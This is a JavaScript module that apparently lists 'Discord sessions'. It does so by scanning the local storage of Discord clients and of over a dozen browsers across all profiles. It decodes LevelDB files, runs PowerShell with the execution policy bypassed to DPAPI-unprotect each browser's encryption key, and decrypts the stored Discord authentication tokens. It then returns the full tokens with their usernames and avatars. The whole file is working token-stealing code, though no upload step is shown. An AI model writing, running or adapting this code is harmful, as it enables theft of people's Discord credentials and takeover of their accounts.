const fs = require("fs");
const path = require("path");
const crypto = require("crypto");
const { execFile } = require("child_process");
const { DiscordIdentityResolver, parseTokenId } = require("./discordIdentity");

const CHANNEL_DIRS = ["discordcanary", "discordptb", "discord"];

const ENC_TOKEN_RE = /dQw4w9WgXcQ:([A-Za-z0-9_+\/=]{20,})/g;
const PLAIN_TOKEN_RE = /mfa\.[\w-]{80,}|[\w-]{24,}\.[\w-]{4,}\.[\w-]{25,}/g;

const CACHE_TTL = 5 * 60 * 1000;

let cache = { at: null, sessions: [] };
let scanning = null;
const identities = new DiscordIdentityResolver();

const aesKeyCache = new Map();

function readVarint(buf, p) {
  let r = 0;
  let s = 0;
  while (true) {
    const c = buf[p++];
    r |= (c & 0x7f) << s;
    if (!(c & 0x80)) break;
    s += 7;
  }
  return [r, p];
}

function snappyDecompress(input) {
  const [expected, start] = readVarint(input, 0);
  if (expected > 64 * 1024 * 1024) throw new Error("implausible length " + expected);
  const out = [];
  let ip = start;
  const end = input.length;
  while (ip < end) {
    const tag = input[ip++];
    const type = tag & 0x3;
    if (type === 0) {
      let len = (tag >> 2) + 1;
      if ((tag >> 2) >= 60) {
        const n = (tag >> 2) - 59;
        let lenMinus1 = 0;
        for (let i = 0; i < n; i++) lenMinus1 |= input[ip + i] << (8 * i);
        ip += n;
        len = lenMinus1 + 1;
      }
      for (let i = 0; i < len; i++) out.push(input[ip + i]);
      ip += len;
    } else {
      let len;
      let offset;
      if (type === 1) {
        len = ((tag >> 2) & 0x7) + 4;
        offset = ((tag >> 5) << 8) | input[ip++];
      } else if (type === 2) {
        len = (tag >> 2) + 1;
        offset = input[ip] | (input[ip + 1] << 8);
        ip += 2;
      } else {
        len = (tag >> 2) + 1;
        offset = input[ip] | (input[ip + 1] << 8) | (input[ip + 2] << 16) | (input[ip + 3] << 24);
        ip += 4;
      }
      const src = out.length - offset;
      if (src < 0 || offset === 0) throw new Error("bad backreference");
      for (let i = 0; i < len; i++) out.push(out[src + i]);
    }
  }
  if (out.length !== expected) throw new Error("length mismatch " + out.length + " vs " + expected);
  return Buffer.from(out);
}

function parseEntries(payload) {
  const entries = [];
  if (payload.length < 4) return entries;
  const restartCount = payload.readUInt32LE(payload.length - 4);
  let entriesEnd = payload.length - 4;
  if (restartCount >= 0 && restartCount <= 1000) {
    entriesEnd = payload.length - 4 - restartCount * 4;
    if (entriesEnd < 0) entriesEnd = payload.length - 4;
  }
  let p = 0;
  let prevKey = Buffer.alloc(0);
  while (p < entriesEnd) {
    try {
      const [shared, p2] = readVarint(payload, p);
      const [nonShared, p3] = readVarint(payload, p2);
      const [vlen, p4] = readVarint(payload, p3);
      if (shared + nonShared > entriesEnd || p4 + vlen > entriesEnd) break;
      const key = Buffer.concat([prevKey.subarray(0, shared), payload.subarray(p4, p4 + nonShared)]);
      const value = payload.subarray(p4 + nonShared, p4 + nonShared + vlen);
      entries.push({ key: key.toString("latin1"), value: value.toString("latin1") });
      prevKey = key;
      p = p4 + nonShared + vlen;
    } catch {
      break;
    }
  }
  return entries;
}

function readBlockEntries(buf, off, size) {
  if (off + size + 5 > buf.length) return [];
  const type = buf[off + size];
  let data = buf.subarray(off, off + size);
  if (type === 1) {
    try {
      data = snappyDecompress(data);
    } catch {
      return [];
    }
  } else if (type !== 0) {
    return [];
  }
  return parseEntries(data);
}

function parseTable(buf) {
  if (!buf || buf.length < 48) return [];
  const foot = buf.subarray(buf.length - 48);
  let p = 0;
  let r = readVarint(foot, p);
  const metaOff = r[0];
  p = r[1];
  r = readVarint(foot, p);
  const metaSize = r[0];
  p = r[1];
  r = readVarint(foot, p);
  const ixOff = r[0];
  p = r[1];
  r = readVarint(foot, p);
  const ixSize = r[0];
  void metaOff;
  void metaSize;
  if (ixOff < 0 || ixSize < 0 || ixOff + ixSize + 5 > buf.length) return [];
  const indexEntries = readBlockEntries(buf, ixOff, ixSize);
  const blocks = [];
  for (const e of indexEntries) {
    const vb = Buffer.from(e.value, "latin1");
    r = readVarint(vb, 0);
    const boff = r[0];
    r = readVarint(vb, r[1]);
    const bsize = r[0];
    if (boff + bsize <= buf.length) blocks.push([boff, bsize]);
  }
  const kv = [];
  for (const [boff, bsize] of blocks) {
    kv.push(...readBlockEntries(buf, boff, bsize));
  }
  return kv;
}

function parseWal(buf) {
  const entries = [];
  let p = 0;
  while (p + 7 <= buf.length) {
    const len = buf.readUInt16LE(p + 4);
    if (p + 7 + len > buf.length) break;
    const type = buf[p + 6];
    const data = buf.subarray(p + 7, p + 7 + len);
    if ((type === 0 || type === 1) && data.length >= 12) {
      const count = data.readUInt32LE(8);
      let q = 12;
      for (let i = 0; i < count && q < data.length; i++) {
        const t = data[q++];
        const [kl, q2] = readVarint(data, q);
        if (q2 + kl > data.length) break;
        const key = data.subarray(q2, q2 + kl).toString("latin1");
        let value = "";
        let end = q2 + kl;
        if (t === 1) {
          const [vl, q3] = readVarint(data, q2 + kl);
          if (q3 + vl > data.length) break;
          value = data.subarray(q3, q3 + vl).toString("latin1");
          end = q3 + vl;
        }
        entries.push({ key, value });
        q = end;
      }
    }
    p += 7 + len;
  }
  return entries;
}

function unprotectViaDpapi(blob) {
  return new Promise(resolve => {
    const script = [
      "Add-Type -AssemblyName System.Security;",
      "$b=[Convert]::FromBase64String('" + blob.toString("base64") + "');",
      "$k=[System.Security.Cryptography.ProtectedData]::Unprotect($b,$null,[System.Security.Cryptography.DataProtectionScope]::CurrentUser);",
      "[Convert]::ToBase64String($k)",
    ].join(" ");
    execFile(
      "powershell.exe",
      ["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", script],
      { timeout: 20000, windowsHide: true },
      (err, stdout) => {
        if (err) return resolve(null);
        const lines = String(stdout || "").trim().split(/\r?\n/);
        try {
          resolve(Buffer.from(lines[lines.length - 1], "base64"));
        } catch {
          resolve(null);
        }
      }
    );
  });
}

async function getAesKey(rootDir) {
  if (aesKeyCache.has(rootDir)) return aesKeyCache.get(rootDir);
  let key = null;
  try {
    let state;
    try {
      state = JSON.parse(fs.readFileSync(path.join(rootDir, "Local State"), "utf8"));
    } catch {
      state = null;
    }
    const ek = state && state.os_crypt && state.os_crypt.encrypted_key;
    if (ek) {
      const blob = Buffer.from(ek, "base64");
      if (blob.length >= 8 && blob.toString("latin1", 0, 5) === "DPAPI") {
        key = await unprotectViaDpapi(blob.subarray(5));
      }
    }
  } catch {
    key = null;
  }
  if (key) aesKeyCache.set(rootDir, key);
  return key;
}

function decryptToken(b64, aesKey) {
  if (!aesKey) return null;
  try {
    const raw = Buffer.from(b64, "base64");
    if (raw.length < 31) return null;
    const iv = raw.subarray(3, 15);
    const tag = raw.subarray(raw.length - 16);
    const ct = raw.subarray(15, raw.length - 16);
    const d = crypto.createDecipheriv("aes-256-gcm", aesKey, iv);
    d.setAuthTag(tag);
    return Buffer.concat([d.update(ct), d.final()]).toString("utf8");
  } catch {
    return null;
  }
}

function isPlausibleToken(token) {
  if (typeof token !== "string") return false;
  if (token.startsWith("mfa.")) {
    return token.length >= 80 && token.length <= 110;
  }
  const parts = token.split(".");
  if (parts.length === 3) {
    return parts[0].length >= 24 && parts[0].length <= 32 &&
           parts[1].length >= 6 && parts[1].length <= 8 &&
           parts[2].length >= 27 && parts[2].length <= 45;
  }
  return false;
}

function extractTokens(kv, aesKey) {
  const tokens = new Set();
  for (const { value } of kv) {
    for (const m of value.matchAll(ENC_TOKEN_RE)) {
      const t = decryptToken(m[1], aesKey);
      if (t && isPlausibleToken(t)) tokens.add(t);
    }
    for (const m of value.matchAll(PLAIN_TOKEN_RE)) {
      if (isPlausibleToken(m[0])) tokens.add(m[0]);
    }
  }
  return tokens;
}

function maskToken(token) {
  if (!token || typeof token !== "string" || token.length < 20) return "••••••••••••••••";
  const start = token.slice(0, 10);
  const end = token.slice(-6);
  return `${start}...••••••••...${end}`;
}

function extractProfileFuzzy(str, targetId) {
  let pos = 0;
  while ((pos = str.indexOf(targetId, pos)) !== -1) {
    const chunk = str.slice(pos, pos + 300);
    const avMatch = chunk.match(/([a-f0-9]{32})/);
    const avatar = avMatch ? avMatch[1] : null;

    let username = null;
    let m = chunk.match(/"username"\s*:\s*"([^"\\]+)"/);
    if (m) {
      username = m[1];
    } else {
      m = chunk.match(/use[rnema]*[^a-zA-Z0-9]{1,10}([a-zA-Z0-9_.-]{2,32})/);
      if (m && !/^(true|false|null|avatar|tokenStatus|discriminator|\d+)$/.test(m[1])) {
        let candidate = m[1];
        if (/^\d[a-zA-Z]/.test(candidate)) candidate = candidate.slice(1);
        username = candidate;
      }
    }
    if (username) return { id: targetId, username, avatar };
    pos += targetId.length;
  }
  return null;
}

async function scanTokensDetailed() {
  const appData = process.env.APPDATA || "";
  const localAppData = process.env.LOCALAPPDATA || "";
  const targets = [];

  for (const d of [
    { name: "Discord Canary", dir: "discordcanary" },
    { name: "Discord", dir: "discord" },
    { name: "Discord PTB", dir: "discordptb" },
    { name: "Discord Dev", dir: "discorddevelopment" },
    { name: "Lightcord", dir: "Lightcord" },
    { name: "Vesktop", dir: "vesktop" }
  ]) {
    const root = path.join(appData, d.dir);
    for (const sub of ["Local Storage\\leveldb", "Session Storage", "sessionData\\Local Storage\\leveldb"]) {
      const p = path.join(root, sub);
      if (fs.existsSync(p)) targets.push({ source: d.name, root, ldbDir: p });
    }
  }

  for (const o of [
    { name: "Opera GX", dir: "Opera Software\\Opera GX Stable" },
    { name: "Opera", dir: "Opera Software\\Opera Stable" },
    { name: "Opera Crypto", dir: "Opera Software\\Opera Crypto Stable" }
  ]) {
    const root = path.join(appData, o.dir);
    for (const sub of ["Local Storage\\leveldb", "Session Storage"]) {
      const p = path.join(root, sub);
      if (fs.existsSync(p)) targets.push({ source: o.name, root, ldbDir: p });
    }
  }

  for (const c of [
    { name: "Google Chrome", root: path.join(localAppData, "Google", "Chrome", "User Data") },
    { name: "Google Chrome Beta", root: path.join(localAppData, "Google", "Chrome Beta", "User Data") },
    { name: "Google Chrome Dev", root: path.join(localAppData, "Google", "Chrome Dev", "User Data") },
    { name: "Google Chrome Canary", root: path.join(localAppData, "Google", "Chrome SxS", "User Data") },
    { name: "Microsoft Edge", root: path.join(localAppData, "Microsoft", "Edge", "User Data") },
    { name: "Microsoft Edge Beta", root: path.join(localAppData, "Microsoft", "Edge Beta", "User Data") },
    { name: "Microsoft Edge Dev", root: path.join(localAppData, "Microsoft", "Edge Dev", "User Data") },
    { name: "Microsoft Edge Canary", root: path.join(localAppData, "Microsoft", "Edge Canary", "User Data") },
    { name: "Brave", root: path.join(localAppData, "BraveSoftware", "Brave-Browser", "User Data") },
    { name: "Brave Beta", root: path.join(localAppData, "BraveSoftware", "Brave-Browser-Beta", "User Data") },
    { name: "Vivaldi", root: path.join(localAppData, "Vivaldi", "User Data") },
    { name: "Yandex Browser", root: path.join(localAppData, "Yandex", "YandexBrowser", "User Data") },
    { name: "Arc", root: path.join(localAppData, "Arc", "User Data") }
  ]) {
    if (!fs.existsSync(c.root)) continue;
    try {
      for (const item of fs.readdirSync(c.root)) {
        if (item === "Default" || item.startsWith("Profile ") || item === "Guest Profile") {
          const profileName = item === "Default" ? "" : ` (${item})`;
          for (const sub of ["Local Storage\\leveldb", "Session Storage"]) {
            const p = path.join(c.root, item, sub);
            if (fs.existsSync(p)) targets.push({ source: `${c.name}${profileName}`, root: c.root, ldbDir: p });
          }
        }
      }
    } catch {}
  }

  const tokenItems = new Map();
  const localProfiles = new Map();
  const allBufferStrings = [];

  for (const t of targets) {
    try {
      let files = [];
      try { files = fs.readdirSync(t.ldbDir); } catch { continue; }
      let kv = [];
      for (const f of files) {
        if (!/\.(ldb|log)$/.test(f)) continue;
        try {
          const buf = fs.readFileSync(path.join(t.ldbDir, f));
          const str = buf.toString("latin1");
          allBufferStrings.push(str);

          const maMatches = str.matchAll(/"id"\s*:\s*"(\d+)"[^{}]*?"avatar"\s*:\s*("([^"]+)"|null)[^{}]*?"username"\s*:\s*"([^"\\]+)"/g);
          for (const m of maMatches) {
            const uid = m[1];
            if (!localProfiles.has(uid) || !localProfiles.get(uid).avatar) {
              localProfiles.set(uid, { id: uid, avatar: m[3] || null, username: m[4] });
            }
          }

          if (!buf.includes("dQw4w9WgXcQ") && !buf.includes("token") && !buf.includes("mfa.")) continue;
          if (/\.ldb$/.test(f)) kv.push(...parseTable(buf));
          else kv.push(...parseWal(buf));
        } catch {}
      }

      let hasEncrypted = false;
      for (const item of kv) {
        if (item.value && item.value.includes("dQw4w9WgXcQ")) {
          hasEncrypted = true;
          break;
        }
      }
      const aesKey = hasEncrypted ? await getAesKey(t.root) : null;

      for (const { value } of kv) {
        for (const m of value.matchAll(ENC_TOKEN_RE)) {
          const dec = decryptToken(m[1], aesKey);
          if (dec && isPlausibleToken(dec) && !tokenItems.has(dec)) {
            tokenItems.set(dec, { token: dec, source: t.source, id: parseTokenId(dec) });
          }
        }
        for (const m of value.matchAll(PLAIN_TOKEN_RE)) {
          if (isPlausibleToken(m[0]) && !tokenItems.has(m[0])) {
            tokenItems.set(m[0], { token: m[0], source: t.source, id: parseTokenId(m[0]) });
          }
        }
      }
    } catch {}
  }

  for (const item of tokenItems.values()) {
    if (item.id && !localProfiles.has(item.id)) {
      for (const str of allBufferStrings) {
        const found = extractProfileFuzzy(str, item.id);
        if (found) {
          localProfiles.set(item.id, found);
          break;
        }
      }
    }
  }

  return { tokens: [...tokenItems.values()], profiles: localProfiles };
}

async function scanTokens() {
  const { tokens } = await scanTokensDetailed();
  return tokens.map(t => t.token);
}

function resolveUser(token, options) { return identities.resolve(token, options); }
function checkToken(token, options) { return identities.inspect(token, options); }

async function listDiscordSessions(force) {
  const ttl = cache.sessions.length ? CACHE_TTL : 30000;
  if (!force && cache.at !== null && Date.now() - cache.at < ttl) return cache.sessions;
  if (!scanning) scanning = scanOnce(force).then(sessions => {
    cache = { at: Date.now(), sessions }; return sessions;
  }).finally(() => { scanning = null; });
  return scanning;
}

async function scanOnce(force) {
  let tokenItems = [];
  let localProfiles = new Map();
  try {
    const res = await scanTokensDetailed();
    tokenItems = res.tokens || [];
    localProfiles = res.profiles || new Map();
  } catch {
    tokenItems = [];
  }

  const checks = await Promise.all(
    tokenItems.map(item => checkToken(item.token, { maxAgeMs: force ? 0 : CACHE_TTL, timeoutMs: 2200 }).catch(() => null))
  );

  const byId = new Map();
  for (let i = 0; i < tokenItems.length; i++) {
    const item = tokenItems[i];
    const check = checks[i];

    if (check && check.invalid) continue;

    const id = (check && check.user && check.user.id) || item.id || parseTokenId(item.token);
    if (!id) continue;

    const localProf = localProfiles.get(id);
    const username = (check && check.user && check.user.username) || localProf?.username || ("Discord (" + id.slice(-4) + ")");
    const globalName = (check && check.user && check.user.globalName) || localProf?.username || null;
    const avatar = (check && check.user && check.user.avatar) || localProf?.avatar || null;
    const defaultIndex = Number((BigInt(id) >> 22n) % 6n);
    const avatarUrl = avatar
      ? `https://cdn.discordapp.com/avatars/${id}/${avatar}.png?size=128`
      : `https://cdn.discordapp.com/embed/avatars/${defaultIndex}.png`;

    const status = (check && check.user) ? "verified" : "local";

    const existing = byId.get(id);
    const isDiscordClient = item.source && item.source.startsWith("Discord");
    const existingIsDiscord = existing && existing.source && existing.source.startsWith("Discord");

    if (
      !existing ||
      (!existingIsDiscord && isDiscordClient) ||
      (existing.status !== "verified" && status === "verified") ||
      (!existing.avatar && avatar)
    ) {
      byId.set(id, {
        id,
        username,
        globalName,
        avatar,
        token: item.token,
        maskedToken: maskToken(item.token),
        source: item.source,
        status,
        user: {
          id,
          username,
          globalName,
          avatar
        },
        avatarUrl
      });
    }
  }

  return [...byId.values()];
}

function sessionById(id) {
  return cache.sessions.find(s => s.id === id || s.token === id) || null;
}

module.exports = {
  listDiscordSessions,
  sessionById,
  resolveUser,
  checkToken,
  parseTokenId,
  scanTokens,
  scanTokensDetailed,
  maskToken
};
